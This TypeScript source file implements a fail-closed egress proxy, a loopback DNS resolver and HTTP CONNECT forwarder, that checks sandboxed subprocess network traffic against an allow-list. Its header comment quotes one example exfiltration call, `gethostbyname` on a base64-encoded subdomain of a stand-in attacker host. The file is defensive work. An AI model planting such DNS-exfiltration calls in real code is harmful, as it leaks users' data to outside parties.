// Copyright (c) 2026 TechLead 187 LLC
// SPDX-License-Identifier: BUSL-1.1

// harness/runs/egress_proxy.ts — P-SANDBOX.2 (ADR-0166): the mediated subprocess-egress proxy.
//
// P-SANDBOX.1 made the DECLARED `canNetwork` cap real for the DOWNGRADE profiles: a
// suspicious/quarantined chain gets `--unshare-net` — total network deny, the DNS-TXT exfil dies at
// the syscall. But the COMMON case (`trusted-local`, `canNetwork:true`) still ran with raw, unmediated
// network, so a benign-looking `pip install` whose package does `socket.gethostbyname("<b64>.attacker.cn")`
// at import time could still phone home (ADR-0157's named threat, Thom E.'s review). Cutting the network
// entirely there would break `pip install` and every legitimate reach-out.
//
// This module is the middle path: for `canNetwork:true` the sandbox's only route out is a LOOPBACK
// DNS resolver + HTTP proxy that the harness runs (CONNECT tunnels and absolute-form plain-HTTP forwards,
// ADR-0445). Every DNS query, CONNECT and plain-HTTP forward is decided
// by the EXACT SAME brain the agent's own browser/web tools already use — `egressDecisionDetailed`
// (ADR-0062/0106/0108) — so subprocess egress obeys the SAME curated whitelist (P-NETWL), managed
// ceiling (P-ENT.1), and posture (P-NETWL.5) the user already curates. `gethostbyname` on a TXT record
// is now a resolver event we SEE, LOG, and can REFUSE.
//
// FAIL-CLOSED (invariant #3): a subprocess libc call cannot be interactively approved mid-syscall, so
// ONLY an explicit `allow` verdict passes. Everything else — a `prompt` verdict (a foreign ccTLD or a
// public-IP literal under P-NETWL.5's still-prompt heuristics), an unparseable host, or a THROWN
// decision — is DENIED and logged. There is no code path where "cannot decide" becomes "resolve".
//
// DENIED ADDRESSES: the organization's `deniedHosts` addresses and blocks (`deniedAddresses`) also hold for what
// an allowed name resolves to. CONNECT and plain HTTP look the name up once, refuse the request when any address
// is denied, and dial the checked addresses. A DNS answer keeps only the records that are not denied. With any
// address in the list the unspecified addresses are denied too. With no address in the list nothing is looked up
// and answers pass through as they are.
//
// REUSE, never re-derive (invariant): the decision function is `egressDecisionDetailed`, imported. The
// still-prompt heuristics (`isForeignTld`/`isPrivateOrLanHost`/IP-literal) already live inside it, so
// mapping `prompt → deny` here EXTENDS them to subprocess DNS for free.
//
// Scope note (honest, recorded in ADR-0166): the proxy + its decision engine + the sandbox_exec
// plumbing (resolv.conf bind + HTTP(S)_PROXY env) land here and are verified at the loopback level on
// every OS. Binding a privileged in-namespace :53 and funnelling RAW-IP sockets that ignore HTTP_PROXY
// (slirp4netns-style) is P-SANDBOX.4 — until then a raw-IP socket is DROPPED by `--unshare-net`, not
// forwarded. New EventName emission (`dns_query_blocked` etc.) is quarantined to P-SANDBOX.3 (inv #8);
// here we keep an in-memory, observable event log and reuse existing block plumbing.

import { createSocket, type Socket as UdpSocket } from "node:dgram";
import { connect as tcpConnect, createServer as createTcpServer, isIP, type Server as TcpServer, type Socket as TcpSocket, type TcpNetConnectOpts } from "node:net";
import { getServers, type LookupAddress } from "node:dns";
import { lookup as systemLookup } from "node:dns/promises";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deniedAddresses, egressDecisionDetailed, extractHost, type EgressContext } from "../../desktop/egress_policy.ts";
import { managedPolicyNow, type ManagedEgressPolicy } from "../../desktop/managed_config.ts";
import { MAX_AUTHORITY } from "../../desktop/network_whitelist.ts";

export type EgressAction = "allow" | "deny";

/** The reason a subprocess reach-out was allowed or denied — the greppable audit string. */
export interface EgressProxyDecision {
  action: EgressAction;
  /** The (normalized) host we decided on. */
  host: string;
  /** Machine-stable reason: "allowed" | "prompt-not-auto-allowed" | "unparseable-host" | "decision-error" | "unsupported-request" | "lookup-failed". */
  reason: string;
  /** How the underlying brain decided: "whitelist" | "allow-all" | "host" | "fail-closed". */
  via: string;
}

/** One mediated reach-out, kept in an in-memory ring so tests/demos (and, in P-SANDBOX.3, the Security
 *  panel) can observe what the proxy saw. `channel` distinguishes a DNS query from the HTTP proxy
 *  listener; `connect` covers both CONNECT tunnels and absolute-form plain-HTTP forwards (ADR-0445). */
export interface ProxyEvent {
  channel: "dns" | "connect";
  decision: EgressProxyDecision;
}

/** Says whether an address an allowed name resolves to is one the organization denies. */
export type Denies = (address: string) => boolean;

/** What the brain says about one host; `denies` holds an allowed name's addresses to the denied list. */
export interface BrainDecision { verdict: "allow" | "prompt"; via: string; denies?: Denies }

/** The pluggable decision brain. Returns the RAW verdict (allow/prompt) + how it was reached. Injectable
 *  so tests are hermetic; the default reuses `egressDecisionDetailed` — the agent's own egress brain. */
export type DecideFn = (host: string, ctx?: EgressContext) => BrainDecision;

/** An allow of `d` held to the organization's denied addresses. A denied list that cannot be read turns it
 *  into a prompt. Pure. */
export function holdDenied(d: BrainDecision, managed: ManagedEgressPolicy | undefined): BrainDecision {
  if (d.verdict !== "allow") return d;
  const denies = deniedAddresses(managed);
  return denies === null ? { verdict: "prompt", via: "host" } : { ...d, denies };
}

/** Default brain: ask the exact same `egressDecisionDetailed` the browser/web tools use. IPv6 literals are
 *  bracketed so the URL parses; everything else rides through unchanged (inv: reuse, never re-derive). */
export const defaultDecide: DecideFn = (host, ctx) => {
  const url = host.includes(":") && !host.startsWith("[") ? `https://[${host}]/` : `https://${host}/`;
  const d = egressDecisionDetailed(url, ctx);
  return holdDenied({ verdict: d.verdict, via: d.via }, managedPolicyNow().config?.security?.egress);
};

/** The longest DNS name, without its trailing dot. */
const MAX_NAME = 253;

/** Normalize a DNS QNAME or a CONNECT `host[:port]` target to a bare host: lowercased, port stripped,
 *  IPv6 unbracketed, trailing dot dropped. The URL parser reads it (egress_policy.ts extractHost), and a name
 *  that is not its own parsed host, case and one trailing dot aside, is refused: the name decided on is the name
 *  resolved and dialed. Returns "" for anything else, which the caller MUST treat as a deny (fail-closed). Pure. */
export function normalizeHost(raw: string): string {
  const h = String(raw ?? "").toLowerCase();
  const name = h.replace(/:\d+$/, "").replace(/\.$/, "");
  if (name.length > MAX_NAME) return "";
  const bareV6 = /^[0-9a-f:.]*$/.test(h) && h.indexOf(":") !== h.lastIndexOf(":");
  const host = h && extractHost(bareV6 ? h : `https://${h}`); // a port out of range has no host
  if (!host) return "";
  if (host.includes(":")) return bareV6 || /^\[[0-9a-f:.]+\](?::\d+)?$/.test(h) ? host : "";
  return name === host ? host : "";
}

/**
 * The security keystone, PURE: decide a single subprocess reach-out to `host`. Only an explicit `allow`
 * verdict passes; a `prompt` (foreign ccTLD / public-IP literal / not-yet-approved host), an unparseable
 * host, or a decision that THROWS all deny. Over-tested (this is the gate the DNS-TXT exfil hits).
 * An address literal the organization denies is refused; an allowed name carries `denies` for the addresses it
 * resolves to.
 */
export function decideEgress(host: string, decide: DecideFn = defaultDecide, ctx?: EgressContext): EgressProxyDecision & { denies?: Denies } {
  const h = normalizeHost(host);
  if (!h) return { action: "deny", host: String(host ?? "").trim(), reason: "unparseable-host", via: "fail-closed" };
  let d: BrainDecision;
  try {
    d = decide(h, ctx);
    if (d.verdict === "allow" && isIP(h) && d.denies?.(h)) d = { verdict: "prompt", via: "host" };
  } catch {
    return { action: "deny", host: h, reason: "decision-error", via: "fail-closed" };
  }
  if (d.verdict === "allow") return { action: "allow", host: h, reason: "allowed", via: d.via, denies: d.denies };
  return { action: "deny", host: h, reason: "prompt-not-auto-allowed", via: d.via };
}

// ── DNS wire format (RFC 1035): enough to read one question, rebuild it and craft a REFUSED reply ──────

/** The labels of the first question's QNAME (offset 12) and the offset after it; null when malformed or cut short. */
function readQname(buf: Uint8Array): { labels: string[]; end: number } | null {
  const labels: string[] = [];
  let i = 12; // skip the 12-byte header
  let guard = 0;
  while (i < buf.length && guard++ < 128) {
    const len = buf[i]!;
    if (len === 0) return { labels, end: i + 1 };
    if (len & 0xc0) return null; // a compression pointer in a QNAME is malformed for a query: refuse
    i += 1;
    if (i + len > buf.length) return null;
    let label = "";
    for (let j = 0; j < len; j++) label += String.fromCharCode(buf[i + j]!);
    labels.push(label);
    i += len;
  }
  return null;
}

/** The first question's domain, for the record of a refused packet. Malformed / truncated → "". Pure. */
export function parseDnsQuestion(buf: Uint8Array): string {
  return readQname(buf)?.labels.join(".") ?? "";
}

/** What the proxy takes from a DNS query. `ednsSize` is the UDP size of an EDNS record, null without one. */
export interface DnsQuery { name: string; type: number; cls: number; ednsSize: number | null }

/** Read a plain query with exactly one question; null (⇒ deny) for anything else. A label holds printable ASCII
 *  only, and no dot: joined with dots, the labels are the name and nothing else. Pure. */
export function parseDnsQuery(buf: Uint8Array): DnsQuery | null {
  const q = readQname(buf);
  if (!q || q.end + 4 > buf.length) return null;
  const u16 = (at: number) => (buf[at]! << 8) | buf[at + 1]!;
  if (buf[2]! & 0xf8 || u16(4) !== 1) return null; // a reply, another opcode, or not one question
  if (q.labels.some((l) => /[^\x21-\x7e]|\./.test(l))) return null;
  const extra = q.end + 4; // the first additional record; EDNS is type 41 on the root name, its class the UDP size
  const edns = u16(6) === 0 && u16(8) === 0 && u16(10) > 0 && extra + 11 <= buf.length && buf[extra] === 0 && u16(extra + 1) === 41;
  return { name: q.labels.join("."), type: u16(q.end), cls: u16(q.end + 2), ednsSize: edns ? u16(extra + 3) : null };
}

/** The packet sent upstream for an allowed query: the id and flags of `query`, one question for `name`, and an EDNS
 *  record that carries only the UDP size when the query had one. Pure. */
function buildQuery(query: Uint8Array, q: DnsQuery, name: string): Uint8Array {
  const out = [...query.subarray(0, 4), 0, 1, 0, 0, 0, 0, 0, q.ednsSize === null ? 0 : 1];
  for (const l of name.split(".")) out.push(l.length, ...Buffer.from(l, "latin1"));
  out.push(0, q.type >> 8, q.type & 255, q.cls >> 8, q.cls & 255);
  if (q.ednsSize !== null) out.push(0, 0, 41, q.ednsSize >> 8, q.ednsSize & 255, 0, 0, 0, 0, 0, 0);
  return Uint8Array.from(out);
}

/** Build a REFUSED (RCODE 5) response that echoes the query's header + question and carries no answers.
 *  A denied `gethostbyname` therefore fails to resolve — the exfil channel is dead — and the failure is
 *  a clean DNS error the child sees, not a hang. Pure. */
export function buildRefusal(query: Uint8Array): Uint8Array {
  const out = Uint8Array.from(query);
  if (out.length < 12) return out;
  out[2] = (out[2]! & 0x01) | 0x80; // QR=1, preserve RD, clear opcode/AA/TC
  out[3] = 0x05; // RA=0, Z=0, RCODE=5 (REFUSED)
  out[6] = 0; out[7] = 0; // ANCOUNT = 0
  out[8] = 0; out[9] = 0; // NSCOUNT = 0
  out[10] = 0; out[11] = 0; // ARCOUNT = 0
  return out;
}

/** `answer` without the records the child may not have: denied A and AAAA records, and every HTTPS and SVCB
 *  record (they carry address hints). When a record is left out only the address records remain, each owned by
 *  the question's name. The authority and additional sections are always dropped. Null when the answer cannot be
 *  read. Writes into `answer`. */
function filterAnswer(answer: Buffer, denies: Denies): Buffer | null {
  if (answer.length < 12 || answer.readUInt16BE(4) !== 1) return null;
  /** The offset after the name at `i`, or -1. */
  const skipName = (i: number): number => {
    while (i < answer.length) {
      const len = answer[i]!;
      if (len === 0) return i + 1;
      if (len >= 0xc0) return i + 2 <= answer.length ? i + 2 : -1;
      if (len >= 0x40) return -1;
      i += 1 + len;
    }
    return -1;
  };
  let i = skipName(12);
  if (i < 0 || i + 4 > answer.length) return null;
  const questionEnd = (i += 4);
  const kept: Buffer[] = [];
  let dropped = false;
  for (let n = answer.readUInt16BE(6); n > 0; n--) {
    const at = skipName(i); // the record's type, class, TTL and data length follow its owner
    if (at < 0 || at + 10 > answer.length) return null;
    const type = answer.readUInt16BE(at);
    const length = answer.readUInt16BE(at + 8);
    i = at + 10 + length;
    if (i > answer.length) return null;
    if (type === 1 || type === 28) {
      if (length !== (type === 1 ? 4 : 16)) return null;
      const data = answer.subarray(at + 10, i);
      const address = type === 1 ? data.join(".") : Array.from({ length: 8 }, (_, g) => data.readUInt16BE(g * 2).toString(16)).join(":");
      if (denies(address)) dropped = true;
      else kept.push(Buffer.from([0xc0, 0x0c]), answer.subarray(at, i));
    } else if (type === 64 || type === 65) dropped = true;
  }
  const out = dropped ? Buffer.concat([answer.subarray(0, questionEnd), ...kept]) : answer.subarray(0, i);
  if (dropped) out.writeUInt16BE(kept.length / 2, 6);
  out.writeUInt32BE(0, 8); // authority and additional counts
  return out;
}

// ── the proxy: a loopback DNS resolver + HTTP CONNECT listener, both decision-gated ────────────────────

/** What a started proxy exposes to the sandbox wiring. `resolvConfPath` is a generated `resolv.conf`
 *  bound over the child's /etc/resolv.conf so its stub resolver targets us; `httpProxyUrl` is set as
 *  HTTP(S)_PROXY so libcurl/requests/pip tunnel through us. */
export interface EgressProxyEndpoint {
  host: string;
  dnsPort: number;
  httpPort: number;
  resolvConfPath: string;
  httpProxyUrl: string;
}

export interface EgressProxyOpts {
  decide?: DecideFn;
  ctx?: EgressContext;
  /** Upstream DNS resolver for ALLOWED queries (injectable for tests). Defaults to the system resolver. */
  upstream?: { host: string; port: number };
  /** Resolves an allowed name for CONNECT and plain HTTP while addresses are denied (injectable for tests). */
  lookup?: (host: string) => Promise<LookupAddress[]>;
  /** Cap on the in-memory event ring (oldest dropped). */
  maxEvents?: number;
  onEvent?: (e: ProxyEvent) => void;
}

const LOOPBACK = "127.0.0.1";
/** Cap on a buffered plain-HTTP request head (bodies are never buffered). Over it ⇒ 431, refused. */
const MAX_HEAD = 64 * 1024;
/** Cap on a CONNECT line. Over it ⇒ 431, refused before the target is read. */
const MAX_CONNECT_LINE = 8 * 1024;

/** Connect options that dial the addresses already checked instead of resolving the name again. */
const pinned = (addresses: LookupAddress[] | undefined): Pick<TcpNetConnectOpts, "lookup"> =>
  addresses ? { lookup: (_host, _options, done) => done(null, addresses) } : {};

export class EgressProxy {
  readonly events: ProxyEvent[] = [];
  private readonly decide: DecideFn;
  private readonly ctx?: EgressContext;
  private readonly upstream: { host: string; port: number };
  private readonly lookup: (host: string) => Promise<LookupAddress[]>;
  private readonly maxEvents: number;
  private readonly onEvent?: (e: ProxyEvent) => void;
  private dns?: UdpSocket;
  private http?: TcpServer;
  private live = false;
  private ep: EgressProxyEndpoint | null = null;
  private readonly sockets = new Set<TcpSocket>();

  constructor(opts: EgressProxyOpts = {}) {
    this.decide = opts.decide ?? defaultDecide;
    this.ctx = opts.ctx;
    const sys = safeSystemResolver();
    this.upstream = opts.upstream ?? { host: sys, port: 53 };
    this.lookup = opts.lookup ?? ((host) => systemLookup(host, { all: true }));
    this.maxEvents = opts.maxEvents ?? 500;
    this.onEvent = opts.onEvent;
  }

  running(): boolean {
    return this.live;
  }
  endpoint(): EgressProxyEndpoint | null {
    return this.ep;
  }

  /** PURE-ish helper (the decision is pure; the logging is the side effect): decide + record one host. */
  decideHost(host: string, channel: "dns" | "connect"): EgressProxyDecision {
    // A DNS name has no port.
    if (channel === "dns" && host.includes(":")) return this.record(channel, { action: "deny", host, reason: "unparseable-host", via: "fail-closed" });
    const { denies: _, ...decision } = decideEgress(host, this.decide, this.ctx);
    return this.record(channel, decision);
  }

  /** The decision for a CONNECT or plain-HTTP target, recorded once. While addresses are denied, an allowed
   *  name is looked up: any denied address refuses it, otherwise `addresses` are the ones to dial. */
  private async decideDial(target: string): Promise<{ decision: EgressProxyDecision; addresses?: LookupAddress[] }> {
    const { denies, ...decision } = decideEgress(target, this.decide, this.ctx);
    const { host } = decision;
    if (!denies || isIP(host)) return { decision: this.record("connect", decision) };
    let addresses: LookupAddress[] = [];
    try {
      addresses = await this.lookup(host);
    } catch {
      /* refused below */
    }
    if (!addresses.length) return { decision: this.record("connect", { action: "deny", host, reason: "lookup-failed", via: "fail-closed" }) };
    if (addresses.some((a) => denies(a.address))) return { decision: this.record("connect", { action: "deny", host, reason: "prompt-not-auto-allowed", via: "host" }) };
    return { decision: this.record("connect", decision), addresses };
  }

  /** Every decision is logged here. A refused name can be any text: at most MAX_NAME characters of it are kept. */
  private record(channel: "dns" | "connect", full: EgressProxyDecision): EgressProxyDecision {
    const decision = full.host.length > MAX_NAME ? { ...full, host: full.host.slice(0, MAX_NAME) } : full;
    const event: ProxyEvent = { channel, decision };
    this.events.push(event);
    if (this.events.length > this.maxEvents) this.events.shift();
    try {
      this.onEvent?.(event);
    } catch {
      /* an observer must never break mediation */
    }
    return decision;
  }

  /** Bring up both listeners on loopback and write the generated resolv.conf. Idempotent: a second call
   *  returns the existing endpoint. `dnsPort`/`httpPort` default to ephemeral (tests); the live spawn
   *  wiring requests fixed ports. */
  async start(o: { host?: string; dnsPort?: number; httpPort?: number } = {}): Promise<EgressProxyEndpoint> {
    if (this.live && this.ep) return this.ep;
    const host = o.host ?? LOOPBACK;
    const dnsPort = await this.startDns(host, o.dnsPort ?? 0);
    const httpPort = await this.startHttp(host, o.httpPort ?? 0);
    const dir = mkdtempSync(join(tmpdir(), "lucid-egress-"));
    const resolvConfPath = join(dir, "resolv.conf");
    // A stub resolver reads only `nameserver`; the port is implied :53 in-namespace (P-SANDBOX.4 binds it).
    writeFileSync(resolvConfPath, `# LUCID mediated egress (P-SANDBOX.2, ADR-0166)\nnameserver ${host}\noptions timeout:2 attempts:1\n`, "utf8");
    this.live = true;
    this.ep = { host, dnsPort, httpPort, resolvConfPath, httpProxyUrl: `http://${host}:${httpPort}` };
    return this.ep;
  }

  /** Tear both listeners down and drop any in-flight tunnels. After stop(), the endpoint is gone and a
   *  child steered here can no longer resolve/connect — the fail-closed "proxy dead ⇒ egress denied". */
  async stop(): Promise<void> {
    this.live = false;
    this.ep = null;
    for (const s of this.sockets) {
      try {
        s.destroy();
      } catch {
        /* best effort */
      }
    }
    this.sockets.clear();
    await new Promise<void>((res) => (this.dns ? this.dns.close(() => res()) : res()));
    await new Promise<void>((res) => (this.http ? this.http.close(() => res()) : res()));
    this.dns = undefined;
    this.http = undefined;
  }

  /** Bind the DNS listener. Tries the requested port (the live wiring asks for a privileged :53 so a
   *  bound resolv.conf can point at us) and, if that bind fails (EACCES on an unprivileged host, or the
   *  port is taken), FALLS BACK to an ephemeral port instead of failing the whole proxy. The caller reads
   *  the returned port: a non-:53 result means it must NOT bind resolv.conf (DNS stays with the host
   *  resolver; HTTP(S) is still mediated). This keeps the proxy always-up and never bricks networking. */
  private async startDns(host: string, port: number): Promise<number> {
    try {
      return await this.bindDns(host, port);
    } catch {
      if (port === 0) throw new Error("could not bind the mediated DNS listener on an ephemeral port");
      return this.bindDns(host, 0); // graceful degrade: ephemeral (⇒ caller skips the resolv.conf bind)
    }
  }

  private bindDns(host: string, port: number): Promise<number> {
    return new Promise((resolve, reject) => {
      const sock = createSocket("udp4");
      const onErr = (e: unknown) => {
        sock.removeAllListeners();
        try {
          sock.close();
        } catch {
          /* ignore */
        }
        reject(e);
      };
      sock.once("error", onErr);
      sock.bind(port, host, () => {
        sock.removeListener("error", onErr);
        sock.on("error", () => {
          /* a per-datagram error must not tear the listener down */
        });
        sock.on("message", (msg, rinfo) => this.onDnsQuery(sock, msg, rinfo.port, rinfo.address));
        this.dns = sock;
        resolve(sock.address().port);
      });
    });
  }

  private onDnsQuery(sock: UdpSocket, msg: Buffer, port: number, address: string): void {
    const query = parseDnsQuery(msg);
    let denies: Denies | undefined;
    let decision: EgressProxyDecision;
    if (query && !query.name.includes(":")) { // a DNS name has no port
      const { denies: held, ...decided } = decideEgress(query.name, this.decide, this.ctx);
      denies = held;
      decision = this.record("dns", decided);
    } else decision = this.record("dns", { action: "deny", host: query?.name ?? parseDnsQuestion(msg), reason: "unparseable-host", via: "fail-closed" });
    if (!query || decision.action === "deny") {
      try {
        sock.send(buildRefusal(msg), port, address); // REFUSED — never touches the upstream
      } catch {
        /* the child sees no reply ⇒ still fails closed */
      }
      return;
    }
    // Allowed: send a query rebuilt from the decided name to the upstream resolver and relay its answer, verbatim
    // unless addresses are denied.
    const relay = createSocket("udp4");
    let done = false;
    const finish = () => {
      if (done) return;
      done = true;
      try {
        relay.close();
      } catch {
        /* ignore */
      }
    };
    const timer = setTimeout(() => {
      // Upstream did not answer in time — send REFUSED rather than hang (fail-closed on the timeout too).
      try {
        sock.send(buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    }, 4000);
    relay.on("error", () => {
      clearTimeout(timer);
      try {
        sock.send(buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    });
    relay.on("message", (answer) => {
      clearTimeout(timer);
      try {
        sock.send(denies ? filterAnswer(answer, denies) ?? buildRefusal(msg) : answer, port, address);
      } catch {
        /* ignore */
      }
      finish();
    });
    try {
      relay.send(buildQuery(msg, query, decision.host), this.upstream.port, this.upstream.host);
    } catch {
      clearTimeout(timer);
      try {
        sock.send(buildRefusal(msg), port, address);
      } catch {
        /* ignore */
      }
      finish();
    }
  }

  private startHttp(host: string, port: number): Promise<number> {
    return new Promise((resolve, reject) => {
      const server = createTcpServer((client) => this.onHttpClient(client));
      server.on("error", reject);
      server.listen(port, host, () => {
        this.http = server;
        const addr = server.address();
        resolve(typeof addr === "object" && addr ? addr.port : port);
      });
    });
  }

  private onHttpClient(client: TcpSocket): void {
    this.sockets.add(client);
    client.once("close", () => this.sockets.delete(client));
    client.on("error", () => client.destroy());
    client.once("data", async (chunk) => {
      const eol = chunk.indexOf("\r\n");
      const line = chunk.toString("latin1", 0, eol < 0 ? chunk.length : eol);
      if (line.length > MAX_CONNECT_LINE && /^CONNECT\s/i.test(line)) {
        this.record("connect", { action: "deny", host: "", reason: "unsupported-request", via: "fail-closed" });
        client.end("HTTP/1.1 431 Request Header Fields Too Large\r\nConnection: close\r\n\r\nLUCID egress proxy: the CONNECT line is too long.\r\n");
        return;
      }
      const m = /^CONNECT\s+(\S+)\s+HTTP\/1\.[01]/i.exec(line);
      if (!m) {
        this.forward(client, chunk); // ADR-0445: absolute-form plain HTTP, same brain; anything else refused
        return;
      }
      const target = m[1]!;
      const { decision, addresses } = await this.decideDial(target);
      if (client.destroyed || client.writableEnded) return; // the client left, or stop() ran, during the lookup
      if (decision.action === "deny") {
        client.end(`HTTP/1.1 403 Forbidden\r\nConnection: close\r\n\r\nLUCID egress proxy: ${decision.host} denied (${decision.reason}).\r\n`);
        return;
      }
      this.tunnel(client, target, addresses);
    });
  }

  private tunnel(client: TcpSocket, target: string, addresses?: LookupAddress[]): void {
    const host = normalizeHost(target);
    const portMatch = /:(\d+)$/.exec(target);
    const port = portMatch ? Number(portMatch[1]) : 443;
    const upstream = tcpConnect({ host, port, ...pinned(addresses) }, () => {
      client.write("HTTP/1.1 200 Connection Established\r\nConnection: close\r\n\r\n");
      client.pipe(upstream);
      upstream.pipe(client);
    });
    this.sockets.add(upstream);
    upstream.once("close", () => this.sockets.delete(upstream));
    upstream.on("error", () => {
      try {
        client.end("HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n");
      } catch {
        /* ignore */
      }
      upstream.destroy();
    });
  }

  /** ADR-0445: forward one absolute-form plain-HTTP request (`GET http://host:port/path HTTP/1.1`), the
   *  shape local model servers (ollama, llama.cpp, vLLM) receive from a client under HTTP_PROXY. The
   *  host goes through the SAME `decideDial` as CONNECT; deny ⇒ 403 and the target is never dialed. The
   *  head is buffered (capped) only to rewrite it to origin-form with `Connection: close`; bodies in both
   *  directions are piped unbuffered, so SSE/chunked streams flow for as long as the server sends. */
  private forward(client: TcpSocket, first: Buffer | string): void {
    let buf = typeof first === "string" ? Buffer.from(first, "latin1") : first; // no setEncoding ⇒ always a Buffer
    const refuse = (status: string) => {
      client.removeListener("data", onData);
      const line = buf.toString("latin1").split("\r\n", 1)[0] ?? "";
      this.record("connect", { action: "deny", host: hostFromAbsoluteUri(line), reason: "unsupported-request", via: "fail-closed" });
      client.end(`HTTP/1.1 ${status}\r\nConnection: close\r\n\r\nLUCID egress proxy: only CONNECT tunnels and absolute-form http:// requests are mediated (ADR-0166, ADR-0445).\r\n`);
    };
    const onData = (more: Buffer) => {
      buf = Buffer.concat([buf, more]);
      tryHead();
    };
    const tryHead = async () => {
      const end = buf.indexOf("\r\n\r\n");
      if (end < 0) {
        if (buf.length > MAX_HEAD) refuse("431 Request Header Fields Too Large");
        return;
      }
      client.removeListener("data", onData);
      client.pause(); // body bytes wait in the socket until the upstream is up
      const [line = "", ...headers] = buf.subarray(0, end).toString("latin1").split("\r\n");
      const m = /^([A-Z]+) (http:\/\/\S+) (HTTP\/1\.[01])$/i.exec(line);
      // The parser skips any number of slashes before the authority, and reads a backslash as one.
      const authority = m?.[2]!.replace(/^http:[\\/]+/i, "").split(/[\\/?#]/, 1)[0] ?? "";
      if (authority.length > MAX_AUTHORITY) return refuse("431 Request Header Fields Too Large");
      let url: URL | null = null;
      try {
        url = m ? new URL(m[2]!) : null;
      } catch {
        /* unparseable ⇒ refused below */
      }
      if (!m || !url) return refuse("400 Bad Request");
      const { decision, addresses } = await this.decideDial(url.host);
      if (client.destroyed || client.writableEnded) return;
      if (decision.action === "deny") {
        client.end(`HTTP/1.1 403 Forbidden\r\nConnection: close\r\n\r\nLUCID egress proxy: ${decision.host} denied (${decision.reason}).\r\n`); // byte-identical to a denied CONNECT
        return;
      }
      // Origin-form, Host from the URI (RFC 9112 3.2.2), hop-by-hop headers dropped, one request per connection.
      const kept = headers.filter((h) => !/^(host|connection|proxy-connection|keep-alive|proxy-authorization)\s*:/i.test(h));
      const head = [`${m[1]} ${url.pathname}${url.search} ${m[3]}`, `Host: ${url.host}`, ...kept, "Connection: close", "", ""].join("\r\n");
      this.dial(client, decision.host, Number(url.port || 80), Buffer.concat([Buffer.from(head, "latin1"), buf.subarray(end + 4)]), addresses);
    };
    client.on("data", onData);
    tryHead();
  }

  private dial(client: TcpSocket, host: string, port: number, head: Buffer, addresses?: LookupAddress[]): void {
    let connected = false;
    const badGateway = () => {
      if (!connected) client.end("HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\n\r\n");
      else client.destroy();
    };
    let upstream: TcpSocket;
    try {
      upstream = tcpConnect({ host, port, ...pinned(addresses) }, () => {
        connected = true;
        upstream.write(head);
        client.pipe(upstream);
        upstream.pipe(client);
      });
    } catch {
      badGateway();
      return;
    }
    this.sockets.add(upstream);
    upstream.once("close", () => this.sockets.delete(upstream));
    client.once("close", () => upstream.destroy());
    upstream.on("error", () => {
      badGateway();
      upstream.destroy();
    });
  }
}

/** First system DNS server, or a safe public fallback. Never throws — a bad resolver list must not stop
 *  the proxy from coming up (a denied query never reaches the upstream anyway). */
function safeSystemResolver(): string {
  try {
    const s = getServers().filter((x) => x && !x.startsWith("fe80"));
    return s[0] ?? "1.1.1.1";
  } catch {
    return "1.1.1.1";
  }
}

/** P-SANDBOX.3 (ADR-0167): the audit fields for a BLOCKED subprocess reach-out, or null when the event
 *  was allowed (the audit trail records refusals, not every resolve — an allowed reach-out is normal
 *  traffic). Neutral shape (no desktop types) so the harness stays decoupled; the desktop sink maps this
 *  to a canonical SecurityEvent (category `egress`) and emits it through the SAME audit/OCSF pipeline
 *  P-REPORT.10's network reach-outs use. Pure. The `type` values mirror ADR-0157's names. */
export function egressBlockAudit(ev: ProxyEvent): { type: string; tool: string; host: string; reason: string } | null {
  if (ev.decision.action !== "deny") return null;
  const host = ev.decision.host || "(unparsed)";
  return ev.channel === "dns"
    ? { type: "dns_query_blocked", tool: "subprocess-dns", host, reason: `subprocess DNS to ${host} denied (${ev.decision.reason})` }
    : { type: "subprocess_egress_blocked", tool: "subprocess-connect", host, reason: `subprocess CONNECT to ${host} denied (${ev.decision.reason})` };
}

/** Best-effort host from an absolute-URI request line (`GET http://host/path HTTP/1.1`) so the deny is
 *  still logged with the intended host. Returns "" when it can't parse or is too long to (⇒ deny). Pure. */
export function hostFromAbsoluteUri(line: string): string {
  const m = /^\S+\s+([a-z]+:\/\/([^/?#\s]+))/i.exec(line);
  if (!m || m[2]!.length > MAX_AUTHORITY) return "";
  try {
    return new URL(m[1]!).hostname;
  } catch {
    return "";
  }
}

// ── shared singleton for the live spawn wiring ─────────────────────────────────────────────────────────
let shared: EgressProxy | null = null;
/** The last start in flight: starts run one at a time. */
let starting: Promise<unknown> = Promise.resolve();

/** Lazily start (once) a process-wide mediated-egress proxy for the live omp spawn. Returns the running
 *  endpoint, or null if it could not come up — in which case the sandbox wiring FALLS BACK to network-off
 *  (`--unshare-net`), never to raw unmediated network (fail-closed, invariant #3). Callers gate this on an
 *  ISOLATING backend + `canNetwork:true`; on a passthrough there is nothing to steer, so they skip it.
 *  P-SANDBOX.21 (ADR-0826 amendment 2): calls are serialized, so lanes starting together get the one proxy (two
 *  overlapping starts bound two sets of listeners and kept the second), and a start that fails half way (the DNS
 *  listener bound, the HTTP port taken) closes what it bound before the next caller tries. */
export function ensureEgressProxy(o: { host?: string; dnsPort?: number; httpPort?: number; onEvent?: (e: ProxyEvent) => void } = {}): Promise<EgressProxyEndpoint | null> {
  const next = starting.then(async (): Promise<EgressProxyEndpoint | null> => {
    let proxy: EgressProxy | null = null;
    try {
      // The first caller's audit sink wins (one proxy per process); a later call just reuses it.
      if (!shared) shared = new EgressProxy({ onEvent: o.onEvent });
      if (shared.running()) return shared.endpoint();
      proxy = shared;
      return await proxy.start(o);
    } catch {
      shared = null;
      await proxy?.stop().catch(() => { /* nothing more to release */ });
      return null;
    }
  });
  starting = next;
  return next;
}

/** The shared proxy's HTTP URL when it is running, else null. Never starts one: P-SANDBOX.17's git broker
 *  sends the contained agent's network git through the proxy that session already uses, or refuses. */
export function runningEgressProxyUrl(): string | null {
  return shared?.running() ? shared.endpoint()?.httpProxyUrl ?? null : null;
}

/** Stop + clear the shared proxy (used by shutdown paths and tests). */
export async function stopEgressProxy(): Promise<void> {
  if (shared) {
    await shared.stop();
    shared = null;
  }
}
